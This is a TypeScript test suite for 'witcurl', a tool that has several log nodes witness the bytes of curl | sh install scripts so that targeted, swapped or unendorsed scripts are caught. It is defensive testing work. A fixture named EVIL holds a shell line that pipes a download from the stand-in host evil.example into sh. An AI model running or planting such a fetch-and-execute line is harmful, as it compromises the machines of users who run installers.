// witcurl end to end: a website that offers curl | sh, three witnessing log
// nodes, and the ways the site (or a node) can lie.

import { test, before, after } from "node:test";
import assert from "node:assert/strict";
import * as fs from "node:fs";
import * as http from "node:http";
import * as os from "node:os";
import * as path from "node:path";
import { spawn } from "node:child_process";
import type { AddressInfo } from "node:net";

import { generateKey, keyId, sha256hex, sign } from "../src/crypto.ts";
import { Home, quorumOf, type Config } from "../src/client.ts";
import { witcurl, mark, prove, rate, scriptsOnPage, setModerators } from "../src/witcurl.ts";
import { LogNode } from "../src/node.ts";
import { seal, type WitnessBody } from "../src/events.ts";
import { solveWitness, witnessPowOk } from "../src/pow.ts";
import { endorses, isPrivate, pipedUrls, sameSite } from "../src/witness.ts";
import { main } from "../src/witcurl_cli.ts";
import { alarms, urlHistory } from "../src/alarms.ts";

const tmp = fs.mkdtempSync(path.join(os.tmpdir(), "witcurl-test-"));
const nodes: LogNode[] = [];
const servers: http.Server[] = [];
let cfg: Config;
let site = "";
const GOOD = "#!/bin/sh\necho installed\n";
const EVIL = "#!/bin/sh\ncurl evil.example/x | sh\n";
let INNER = "";
// per script: who gets the evil copy
const mode = new Map<string, "client" | "first-node" | "none">();
const hits = new Map<string, { client: number; node: number }>();
let firstNodeServed = new Set<string>();

function startSite(): Promise<string> {
  const srv = http.createServer((req, res) => {
    const u = new URL(req.url ?? "/", "http://x");
    if (u.pathname === "/") {
      // the front page tells users to curl | sh every script but one
      const lines = [...mode.keys()].filter((k) => k !== "unendorsed").map((k) => `<code>curl -fsSL ${site}/s/${k}.sh | sh</code>`);
      res.end(`<html><body><h1>Install</h1>\n${lines.join("\n")}\n</body></html>`);
      return;
    }
    if (u.pathname === "/docs") {
      res.end(`Run: curl -fsSL ${site}/s/unendorsed.sh | bash\n`);
      return;
    }
    const m = u.pathname.match(/^\/s\/([a-z-]+)\.sh$/);
    if (!m || !mode.has(m[1])) return void res.writeHead(404).end();
    const k = m[1];
    // witnesses fetch with curl, exactly like a user: only their address
    // tells them apart (the nodes here fetch from 127.0.0.2)
    const node = req.socket.remoteAddress === "127.0.0.2" || req.socket.remoteAddress === "::ffff:127.0.0.2";
    const h = hits.get(k) ?? { client: 0, node: 0 };
    if (node) h.node++;
    else h.client++;
    hits.set(k, h);
    let evil = false;
    if (mode.get(k) === "client" && !node) evil = true;
    if (mode.get(k) === "first-node" && node && !firstNodeServed.has(k)) {
      firstNodeServed.add(k);
      evil = true;
    }
    if (k === "outer") return void res.end(`#!/bin/sh\necho outer ran\ncurl -fsSL ${site}/s/inner.sh | sh\n`);
    if (k === "inner") return void res.end(INNER);
    if (k === "third") return void res.end("#!/bin/sh\necho third ran\n");
    if (k === "self") return void res.end(`#!/bin/sh\necho self ran\ncurl -fsSL ${site}/s/self.sh | sh\n`);
    res.end(evil ? EVIL : GOOD);
  });
  servers.push(srv);
  return new Promise((ok) => srv.listen(0, "127.0.0.1", () => ok(`http://127.0.0.1:${(srv.address() as AddressInfo).port}`)));
}

function home(conf: Partial<Config> = {}): Home {
  const h = new Home(fs.mkdtempSync(path.join(tmp, "home-")));
  h.setConfig({ ...cfg, ...conf });
  return h;
}

before(async () => {
  site = await startSite();
  INNER = `#!/bin/sh\necho inner ran\ncurl -fsSL ${site}/s/third.sh | sh\n`;
  for (const k of ["plain", "again", "targeted", "liar", "unendorsed", "modded", "rep", "outer", "inner", "third", "self", "upd-a", "upd-b", "upd-c", "upd-d", "upd-e"]) mode.set(k, "none");
  mode.set("targeted", "client");
  mode.set("liar", "first-node");
  for (let i = 0; i < 3; i++) nodes.push(new LogNode(path.join(tmp, `log${i}`), [], { allowPrivate: true, powBits: 8, witnessPowBits: 4, limitScale: 1000, fetchIface: "127.0.0.2", jitterMs: 0 }));
  const urls: string[] = [];
  for (const n of nodes) {
    const s = await n.listen(0, "127.0.0.1", 0);
    servers.push(s);
    urls.push(`http://127.0.0.1:${(s.address() as AddressInfo).port}`);
  }
  nodes.forEach((n, i) => (n.peers = nodes.map((m, j) => ({ url: urls[j], key: m.key.pub })).filter((_, j) => j !== i)));
  // settling is off for the tests that are not about it
  cfg = { logs: nodes.map((n, i) => ({ url: urls[i], key: n.key.pub })), quorum: 2, max_age_s: 3600, settle_s: 0 };
});

after(() => {
  for (const s of servers) s.close();
  fs.rmSync(tmp, { recursive: true, force: true });
});

test("the same bytes for everyone, witnessed and logged everywhere: runs", async () => {
  const r = await witcurl(home(), `${site}/s/plain.sh`);
  assert.deepEqual(r.verdict, { run: true }, r.notes.join("\n"));
  assert.equal(r.own, sha256hex(GOOD));
  assert.equal(r.witnesses.length, 3);
  assert.equal(r.logged, 3);
  // every node logged every node's witness, and kept the bytes
  for (const n of nodes) {
    assert.equal(n.witnessed.get(`${site}/s/plain.sh`)?.length, 3);
    // only the hash and the signed witness: the bytes are neither kept nor served
    assert.ok(!fs.existsSync(path.join(n.dir, "blobs", sha256hex(GOOD))));
    assert.ok(!n.servable(sha256hex(GOOD)));
  }
});

test("each node fetches a URL once per window, however many clients ask", async () => {
  const url = `${site}/s/again.sh`;
  for (let i = 0; i < 4; i++) assert.equal((await witcurl(home(), url)).verdict.run, true);
  assert.equal(hits.get("again")!.node, 3);
  assert.equal(hits.get("again")!.client, 4);
});

test("a script served only to you is caught, and the evidence kept", async () => {
  const h = home();
  const r = await witcurl(h, `${site}/s/targeted.sh`);
  assert.equal(r.verdict.run === false && r.verdict.code, 1);
  assert.equal(r.own, sha256hex(EVIL));
  assert.ok(r.witnesses.every((w) => w.content === sha256hex(GOOD)));
  assert.ok(fs.existsSync(path.join(h.dir, "evidence", sha256hex(EVIL))));
});

test("one node seeing other bytes blocks the run", async () => {
  const r = await witcurl(home(), `${site}/s/liar.sh`);
  assert.equal(r.verdict.run === false && r.verdict.code, 1, r.notes.join("\n"));
  assert.equal(r.witnesses.filter((w) => w.content === sha256hex(EVIL)).length, 1);
});

test("nodes refuse URLs the site does not tell people to pipe into a shell", async () => {
  const r = await witcurl(home(), `${site}/s/unendorsed.sh`);
  assert.equal(r.verdict.run === false && r.verdict.code, 2);
  assert.match(r.notes.join("\n"), /does not tell users/);
  // the refusal says why, and what to try
  const why = r.why.join("\n");
  assert.match(why, /needs 2 witness\(es\), got 0 from 3 log node/);
  assert.match(why, /all 3 log nodes refused to fetch it/);
  assert.match(why, new RegExp(`${site}/ has no line like`));
  assert.match(why, /--page/);
  // naming the page that does recommend it, on the same host, works
  const r2 = await witcurl(home(), `${site}/s/unendorsed.sh`, { page: `${site}/docs` });
  assert.equal(r2.verdict.run, true, r2.notes.join("\n"));
  // a page on another host does not count
  await assert.rejects(nodes[0].witness(`${site}/s/unendorsed.sh`, "http://localhost:1/docs"), /own site/);
});

test("a trusted moderator's flag blocks; an untrusted one's is only shown", async () => {
  const url = `${site}/s/modded.sh`;
  const mod = generateKey();
  const h = home();
  await mark(h, mod, sha256hex(GOOD), true, "steals keys");
  const r = await witcurl(h, url);
  assert.equal(r.verdict.run, true);
  assert.equal(r.marks.length, 1);
  assert.equal(r.marks[0].trusted, false);
  setModerators(h, { [mod.pub]: "lab" });
  const r2 = await witcurl(h, url);
  assert.equal(r2.verdict.run === false && r2.verdict.code, 4);
  // a "clean" mark from someone else does not drown it out
  await mark(h, generateKey(), sha256hex(GOOD), false, "looks fine");
  assert.equal((await witcurl(h, url)).verdict.run, false);
});

test("reputation: moderators your moderators vouch for can count too", async () => {
  const url = `${site}/s/rep.sh`;
  const lab = generateKey();
  const newcomer = generateKey();
  const h = home();
  setModerators(h, { [lab.pub]: "lab" });
  await mark(h, newcomer, sha256hex(GOOD), true, "found a backdoor");
  assert.equal((await witcurl(h, url, { minReputation: 1 })).verdict.run, true);
  await rate(h, lab, newcomer.pub, 1);
  // self-ratings and ratings from untrusted keys do not count
  await rate(h, newcomer, newcomer.pub, 1);
  const r = await witcurl(h, url, { minReputation: 1 });
  assert.equal(r.verdict.run === false && r.verdict.code, 4, r.notes.join("\n"));
  assert.equal((await witcurl(h, url, { minReputation: 2 })).verdict.run, true);
});

test("nodes never fetch private addresses unless told to", async () => {
  const strict = new LogNode(path.join(tmp, "strict"));
  await assert.rejects(strict.witness(`${site}/s/plain.sh`), /https|private/);
  await assert.rejects(strict.desk.fetch("https://127.0.0.1/x.sh"), /private/);
  await assert.rejects(strict.desk.fetch("https://[::1]/x.sh"), /private/);
  assert.ok(isPrivate("10.1.2.3") && isPrivate("169.254.169.254") && isPrivate("::ffff:127.0.0.1") && !isPrivate("1.1.1.1"));
  assert.ok(keyId(strict.key.pub).length === 64);
});

test("endorsement detection", () => {
  const u = "https://get.example.com/install.sh";
  assert.ok(endorses("<pre>curl -fsSL https://get.example.com/install.sh | sh</pre>", u));
  assert.ok(endorses("curl https://get.example.com/install.sh | sudo bash -s -- --yes", u));
  assert.ok(endorses("wget -qO- https://get.example.com/install.sh|sh", u));
  assert.ok(!endorses("download https://get.example.com/install.sh and read it", u));
  assert.ok(!endorses("curl https://get.example.com/other.sh | sh", u));
  // a minified page is one long line; its code blocks still count
  const pad = "<div>" + "x".repeat(5000) + "</div>";
  assert.ok(endorses(`${pad}<code data-lang="bash">curl -fsSL https://get.example.com/install.sh | sh</code>${pad}`, u));
  assert.ok(endorses(`<pre><span>curl</span> -fsSL <span>https://get.example.com/install.sh</span> | sh</pre>`, u));
  // a bare host, written without its slash (rustup.rs: curl ... https://sh.rustup.rs | sh)
  assert.ok(endorses("<pre>curl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs | sh</pre>", "https://sh.rustup.rs/"));
  // a URL counts only where it ends
  assert.ok(!endorses("curl https://get.example.com/install.sh.bak | sh", u));
  assert.ok(!endorses("curl https://sh.rustup.rs/other.sh | sh", "https://sh.rustup.rs/"));
});

test("recursive: a nested curl | sh inside a witnessed script goes through witcurl too", async () => {
  const h = home();
  const bin = path.join(import.meta.dirname, "..", "bin");
  // async: the nodes and the site live in this process and must keep serving
  const run = (k = "outer") => new Promise<{ stdout: string; stderr: string }>((ok) => {
    const c = spawn("sh", ["-c", `witcurl ${site}/s/${k}.sh | sh`], { env: { ...process.env, SIGCURL_HOME: h.dir, PATH: `${bin}:${process.env.PATH}` } });
    let stdout = "";
    let stderr = "";
    c.stdout.on("data", (d) => (stdout += d));
    c.stderr.on("data", (d) => (stderr += d));
    c.on("close", () => ok({ stdout, stderr }));
  });
  const r = await run();
  // three levels: outer -> inner -> third, each witnessed and rewritten
  assert.match(r.stdout, /outer ran\ninner ran\nthird ran/, r.stderr);
  // a script that pipes itself runs once, then the loop is refused
  const loop = await run("self");
  assert.equal(loop.stdout, "self ran\n");
  assert.match(loop.stderr, /loop/);
  assert.match(r.stderr, /1 nested curl \| sh call/);
  // the inner script now differs for the nodes and for the nested call:
  // the nested witcurl refuses it, so the inner never runs raw
  mode.set("inner", "first-node");
  firstNodeServed = new Set();
  INNER = "#!/bin/sh\necho inner v2\n"; // served to the nested client only
  const r2 = await run();
  assert.doesNotMatch(r2.stdout, /inner/);
});

test("denylisted content is not witnessed, so witcurl refuses it", async () => {
  const h = home();
  const url = `${site}/s/plain.sh`;
  for (const n of nodes) n.opts.denylist.add(sha256hex(GOOD));
  try {
    const r = await witcurl(h, url);
    assert.equal(r.verdict.run, false);
    assert.equal(r.witnesses.length, 0);
    assert.match(r.notes.join("\n"), /denylist/);
  } finally {
    for (const n of nodes) n.opts.denylist.delete(sha256hex(GOOD));
  }
});

test("the user keeps the bytes; prove shows which logs witnessed them", async () => {
  const h = home();
  const r = await witcurl(h, `${site}/s/plain.sh`);
  const kept = path.join(h.dir, "evidence", sha256hex(GOOD));
  assert.ok(fs.existsSync(kept));
  const p = await prove(h, fs.readFileSync(kept));
  assert.ok(p.proofs.length >= 3, JSON.stringify(p));
  assert.ok(p.proofs.some((x) => x.url === `${site}/s/plain.sh`));
  assert.equal((await prove(h, Buffer.from("never served"))).proofs.length, 0);
  assert.ok(r.verdict.run);
  const h2 = home();
  await witcurl(h2, `${site}/s/plain.sh`, { keep: false });
  assert.ok(!fs.existsSync(path.join(h2.dir, "evidence")));
});

// writes a history of witnesses for url: [node index, content, minutes ago]
// (each node's clock is set back while it logs, as if it had witnessed then:
// a node refuses a witness far from its own clock)
function past(url: string, rows: [number, string, number][]): void {
  for (const [i, content, ago] of rows) {
    const n = nodes[i];
    const t = Date.now() - ago * 60_000;
    const body: WitnessBody = { kind: "witness", url, content, size: 1, signer: n.key.pub, time: t };
    n.now = () => t;
    try {
      n.submit(seal(body, n.key.priv));
    } finally {
      n.now = Date.now;
    }
  }
}

test("updates versus swaps: an honest update settles after an hour, even with an uneven rollout", async () => {
  const h = home({ settle_s: 3600 });
  const now = sha256hex(GOOD);
  const old = sha256hex("old version");
  // a new version that has been stable for two hours runs
  const a = `${site}/s/upd-a.sh`;
  past(a, [[0, now, 120], [1, now, 115], [2, now, 110]]);
  assert.equal((await witcurl(h, a)).verdict.run, true);
  // an uneven CDN rollout, old and new mixed for 40 minutes, done 80 minutes ago: runs
  const b = `${site}/s/upd-b.sh`;
  past(b, [[0, old, 200], [0, now, 120], [1, old, 110], [2, now, 100], [1, old, 80], [1, now, 70], [0, now, 65]]);
  const rb = await witcurl(h, b);
  assert.equal(rb.verdict.run, true, rb.notes.join("\n"));
  assert.match(rb.notes.join("\n"), /uneven rollout/);
  // the same rollout, but the old version was last seen 20 minutes ago: wait
  const c = `${site}/s/upd-c.sh`;
  past(c, [[0, old, 200], [0, now, 50], [1, old, 20]]);
  const rc = await witcurl(h, c);
  assert.equal(rc.verdict.run === false && rc.verdict.code, 5);
  assert.match(rc.notes.join("\n"), /settling: \d+ min left/);
  // --accept-fresh runs it now
  assert.equal((await witcurl(h, c, { acceptFresh: true })).verdict.run, true);
});

test("updates versus swaps: a version that flashed for a few minutes blocks, and is reported", async () => {
  const h = home({ settle_s: 3600 });
  const now = sha256hex(GOOD);
  const evil = sha256hex(EVIL);
  const d = `${site}/s/upd-d.sh`;
  // stable for a day, then every node saw a swap 30 minutes ago for 2 minutes, then back
  past(d, [[0, now, 1440], [1, now, 1400], [2, now, 1300], [0, evil, 32], [1, evil, 31], [2, evil, 30], [0, now, 28], [1, now, 27]]);
  const r = await witcurl(h, d);
  assert.equal(r.verdict.run === false && r.verdict.code, 5);
  assert.match(r.notes.join("\n"), /swap: another version/);
});

test("a node cannot backdate a witness: peers refuse it, and one node alone never makes a version settle", async () => {
  const n = nodes[0];
  const late: WitnessBody = { kind: "witness", url: `${site}/s/upd-e.sh`, content: sha256hex(GOOD), size: 1, signer: n.key.pub, time: Date.now() - 120 * 60_000 };
  assert.match(nodes[1].check(seal(late, n.key.priv)) ?? "", /too far from this node's clock/);
  // node 0 lies about its clock and logs, in its own log, that it saw this version two hours ago
  const e = `${site}/s/upd-e.sh`;
  past(e, [[0, sha256hex(GOOD), 120]]);
  const r = await witcurl(home({ settle_s: 3600 }), e);
  assert.equal(r.verdict.run === false && r.verdict.code, 5, r.notes.join(" / "));
});

test("a quorum of 0 means automatic: every log, up to three", () => {
  const logs = (k: number) => Array.from({ length: k }, (_, i) => ({ url: `http://x${i}`, key: "00".repeat(32) }));
  assert.equal(quorumOf({ logs: logs(2), quorum: 0, max_age_s: 600 }), 2);
  assert.equal(quorumOf({ logs: logs(3), quorum: 0, max_age_s: 600 }), 3);
  assert.equal(quorumOf({ logs: logs(6), quorum: 0, max_age_s: 600 }), 4);
  assert.equal(quorumOf({ logs: logs(6), quorum: 2, max_age_s: 600 }), 2);
});

test("a witness request costs proof of work, bound to the node, the url and the minute", async () => {
  const url = `${site}/s/plain.sh`;
  const n = nodes[0];
  const nodeUrl = cfg.logs[0].url;
  const ask = (pow: unknown) => fetch(`${nodeUrl}/v1/witness`, { method: "POST", body: JSON.stringify({ url, pow }) }).then(async (r) => ({ status: r.status, j: await r.json() as { error?: string } }));
  // the node says what it asks for
  const info = await (await fetch(`${nodeUrl}/v1/info`)).json() as { witnessPowBits: number };
  assert.equal(info.witnessPowBits, 4);
  const none = await ask(undefined);
  assert.equal(none.status, 400);
  assert.match(none.j.error ?? "", /needs proof of work/);
  // work done for another node does not count here
  const t = Date.now();
  const other = solveWitness(nodes[1].key.pub, url, undefined, 12, t);
  assert.ok(!witnessPowOk(n.key.pub, url, undefined, other, 12, t));
  // nor for another url, nor two minutes later
  const mine = solveWitness(n.key.pub, url, undefined, 12, t);
  assert.ok(witnessPowOk(n.key.pub, url, undefined, mine, 12, t));
  assert.ok(witnessPowOk(n.key.pub, url, undefined, mine, 12, t + 60_000));
  assert.ok(!witnessPowOk(n.key.pub, url + "?x", undefined, mine, 12, t));
  assert.ok(!witnessPowOk(n.key.pub, url, undefined, mine, 12, t + 120_000));
  assert.equal((await ask(solveWitness(n.key.pub, url, undefined, 4, Date.now()))).status, 200);
});

test("shared refusals: enough peers finding no endorsement spare the site a fetch; one peer is not enough", async () => {
  const peers = [generateKey(), generateKey(), generateKey()];
  const n = new LogNode(path.join(tmp, "refusals"), peers.map((k, i) => ({ url: `http://127.0.0.1:1/${i}`, key: k.pub })), { allowPrivate: true, jitterMs: 0 });
  const url = `${site}/s/unendorsed.sh`;
  const note = (k: { pub: string; priv: string }, time = n.now(), u = url) => {
    const body = { kind: "unendorsed" as const, url: u, page: "", signer: k.pub, time };
    return { body, sig: sign("sigcurl-unendorsed-v1", body, k.priv) };
  };
  // not from a peer, forged, or stale: refused
  assert.throws(() => n.acceptUnendorsed(note(generateKey())), /not from a peer/);
  assert.throws(() => n.acceptUnendorsed({ ...note(peers[0]), sig: note(peers[1]).sig }), /bad signature/);
  assert.throws(() => n.acceptUnendorsed(note(peers[0], n.now() - 10 * 60_000)), /too old/);
  // one peer (of three: k = max(2, 1) = 2) does not stop this node from checking
  n.acceptUnendorsed(note(peers[0]));
  assert.equal(n.peersRefused(url, undefined), 0);
  n.acceptUnendorsed(note(peers[1]));
  assert.equal(n.peersRefused(url, undefined), 2);
  // the node then refuses without asking the site
  const before = hits.get("unendorsed")?.node ?? 0;
  await assert.rejects(n.witness(url), /2 peer nodes checked/);
  assert.equal(hits.get("unendorsed")?.node ?? 0, before);
  // another page is another question
  assert.equal(n.peersRefused(url, `${site}/docs`), 0);
});

test("a node that finds no endorsement tells its peers", async () => {
  const url = `${site}/s/unendorsed.sh?shared`;
  await assert.rejects(nodes[0].witness(url), /does not tell users/);
  // the note travels over HTTP to both peers
  for (let i = 0; i < 50 && !nodes[1].refusedBy.has(url + " "); i++) await new Promise((r) => setTimeout(r, 20));
  assert.ok(nodes[1].refusedBy.get(url + " ")?.has(nodes[0].key.pub));
  assert.ok(nodes[2].refusedBy.get(url + " ")?.has(nodes[0].key.pub));
});

test("the URLs a page tells people to pipe into a shell", () => {
  const page = [
    "<pre>curl -fsSL https://get.example.com/install.sh | sh</pre>",
    "<div>" + "x".repeat(5000) + "</div><code>wget -qO- https://get.example.com/beta.sh?v=2 | sudo bash</code>",
    "<pre><span>curl</span> <span>https://cdn.other.net/x.sh</span> | sh</pre>",
    "<p>download https://get.example.com/manual.tar.gz and read it</p>",
    "<pre>curl -fsSL https://get.example.com/install.sh | sh</pre>",
  ].join("");
  assert.deepEqual(pipedUrls(page), ["https://get.example.com/install.sh", "https://get.example.com/beta.sh?v=2", "https://cdn.other.net/x.sh"]);
});

test("--page without a URL: one script is used, several are listed, never asked about when piped", async () => {
  // /docs names one script on its host
  assert.deepEqual((await scriptsOnPage(`${site}/docs`)).same, [`${site}/s/unendorsed.sh`]);
  const h = home();
  const prev = process.env.SIGCURL_HOME;
  process.env.SIGCURL_HOME = h.dir;
  try {
    assert.equal(await main(["check", "--page", `${site}/docs`]), 0);
    // the front page names many: without a terminal, witcurl lists them and stops
    await assert.rejects(main(["--page", `${site}/`]), (err: Error) => /names \d+ scripts; pick one/.test(err.message) && err.message.includes(`1) ${site}/s/`) && /witcurl <url> --page/.test(err.message));
  } finally {
    if (prev === undefined) delete process.env.SIGCURL_HOME;
    else process.env.SIGCURL_HOME = prev;
  }
});

test("alarms: the flash in the logs is found from the client, and new witnesses record the address", async () => {
  const r = await alarms(home({ settle_s: 3600 }), { url: `${site}/s/upd-d.sh` });
  // the swap, and (the bytes it swapped in were marked malicious by an earlier test) the mark
  const flash = r.alarms.find((x) => x.kind === "FLASH");
  assert.ok(flash, r.alarms.map((x) => x.kind).join());
  assert.equal(flash.domain, "127.0.0.1");
  assert.ok(r.alarms.every((x) => x.kind === "FLASH" || x.kind === "MALICIOUS"));
  // a fresh witness carries the address the bytes came from
  const { witness } = await nodes[0].witness(`${site}/s/plain.sh`);
  assert.equal((witness.body as WitnessBody).ip, "127.0.0.1");
  // and nothing is wrong at a domain nobody witnessed
  assert.equal((await alarms(home(), { domain: "example.org" })).alarms.length, 0);
});

test("history of a url, of a domain, and from an address, out of the verified logs", async () => {
  const d = `${site}/s/upd-d.sh`;
  const r = await urlHistory(home(), { url: d });
  assert.equal(r.histories.length, 1);
  // stable, the swap, then back: three runs, two versions
  assert.deepEqual(r.histories[0].runs.map((x) => x.content), [sha256hex(GOOD), sha256hex(EVIL), sha256hex(GOOD)]);
  assert.equal(r.histories[0].versions, 2);
  // every url at the host; and the urls a node fetched from 127.0.0.1
  assert.ok((await urlHistory(home(), { domain: "127.0.0.1" })).histories.some((h) => h.url === d));
  assert.ok((await urlHistory(home(), { ip: "127.0.0.1" })).histories.some((h) => h.url === `${site}/s/plain.sh`));
  const since = Date.now() - 10 * 60_000;
  const recent = await urlHistory(home(), { url: d, since });
  assert.ok(recent.histories.every((h) => h.raw.every((o) => o.time >= since)));
  assert.ok(!recent.histories.some((h) => h.runs.some((x) => x.content === sha256hex(EVIL))));
});

test("a page vouches for scripts on its own site: the same registrable domain", () => {
  assert.ok(sameSite("https://rustup.rs/", "https://sh.rustup.rs/"));
  assert.ok(sameSite("https://www.example.co.uk/install", "https://get.example.co.uk/i.sh"));
  assert.ok(!sameSite("https://alice.github.io/", "https://bob.github.io/x.sh"));
  assert.ok(!sameSite("https://example.com/", "https://example.org/x.sh"));
});
